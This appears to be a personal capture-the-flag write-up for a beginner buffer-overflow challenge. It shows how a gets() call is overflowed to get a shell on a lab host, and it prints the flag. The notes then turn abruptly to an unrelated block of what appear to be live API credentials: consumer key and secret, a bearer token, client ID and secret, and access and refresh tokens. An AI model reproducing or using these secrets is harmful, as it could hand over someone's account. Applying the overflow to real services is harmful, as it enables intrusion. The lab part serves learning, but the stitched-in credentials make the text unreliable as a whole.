qemu-x86_64 -L /usr/x86_64-linux-gnu ./pwn101-1644307211706.pwn101    


We required to locate teh qemu for this as we use aarm64 architecture so we need to simulate x86_64 for x86_64 binaries.

tried feeding in AAAAAAAA

```
qemu-x86_64 -L /usr/x86_64-linux-gnu ./pwn101-1644307211706.pwn101                                   [10.10.14.214]
       ┌┬┐┬─┐┬ ┬┬ ┬┌─┐┌─┐┬┌─┌┬┐┌─┐
        │ ├┬┘└┬┘├─┤├─┤│  ├┴┐│││├┤ 
        ┴ ┴└─ ┴ ┴ ┴┴ ┴└─┘┴ ┴┴ ┴└─┘
                 pwn 101          

Hello!, I am going to shopping.
My mom told me to buy some ingredients.
Ummm.. But I have low memory capacity, So I forgot most of them.
Anyway, she is preparing Briyani for lunch, Can you help me to buy those items :D

Type the required ingredients to make briyani: 
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Thanks, Here's a small gift for you <3
$ ls
pwn101-1644307211706.pwn101  readme.md
$ 
```

using checksec

```
                                                                                                                        
┌──(ajp㉿kali)-[~/codeplay/htb/tryhackme/pwn101]
└─$ checksec --file=./pwn101-1644307211706.pwn101                                                        [10.10.14.214]
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Full RELRO      No canary found   NX enabled    PIE enabled     No RPATH   No RUNPATH   72 Symbols        No    0      1./pwn101-1644307211706.pwn101
                                 
```

NC means we cannot execute code fromthe stack or heap segment

PIE positioing indedependent executable

![alt text](image.png)

it is calling gets function which is dangerous.

CHanges the solution.py.

THis challange you just need to fill teh stack and you will get the shell, even AAAAAAAAAAA fills the shell

```
┌──(global)─(ajp㉿kali)-[~/codeplay/htb/tryhackme/pwn101]
└─$ python3 solution.py REMOTE HOST=10.48.143.154 PORT=9001                                              [10.10.14.214]
[*] '/home/ajp/codeplay/htb/tryhackme/pwn101/pwn101.pwn101'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
[+] Opening connection to 10.48.143.154 on port 9001: Done
[*] Switching to interactive mode
Thanks, Here's a small gift for you <3
$ ls
flag.txt
pwn101
pwn101.c
$ cat flag.txt
THM{7h4t's_4n_3zy_oveRflowwwww}
$  
```
Consumer key

WXqCzM3D1V4AJuECdEPB5q3w9

COnsumer Secret

mESPRS7TIy4Vvjk8m21QvVWCoZVzj3p8AlEsm10fbQpfniCeB1

Bearer token

AAAAAAAAAAAAAAAAAAAAABwoAwIAAAAAQfDiT0A%2B5OsrEfDhqqRrR0q0Flw%3D0dqufU96CT2dp9GuLyC8d750dqcN3CsPhaicMJJDHMuPJ7hzzW

client ID

S1BtRHNvUUJpOWlIUmgxZkd2Xzk6MTpjaQ

Client secret

hgQmPZyemZoae6ETCXYIzk4ga7lwkq8qqI6yfo67vTSrphZdHx

Access token

YU91YVJHalFTRXVMX2ZBZXlBbThLN3pGS1RibFkzbHd2TDNaVHdOZkNqLTc1OjE3OTc3NzE3OTc5MDM6MToxOmF0OjE

REfresh token

YTZWMzNGZXZSLXhuUGpmbnlRdy1Ec0llN2xVNGpTUHhHZXlUY0tiWDRYSGlDOjE3OTc3NzE3OTc5MDM6MTowOnJ0OjE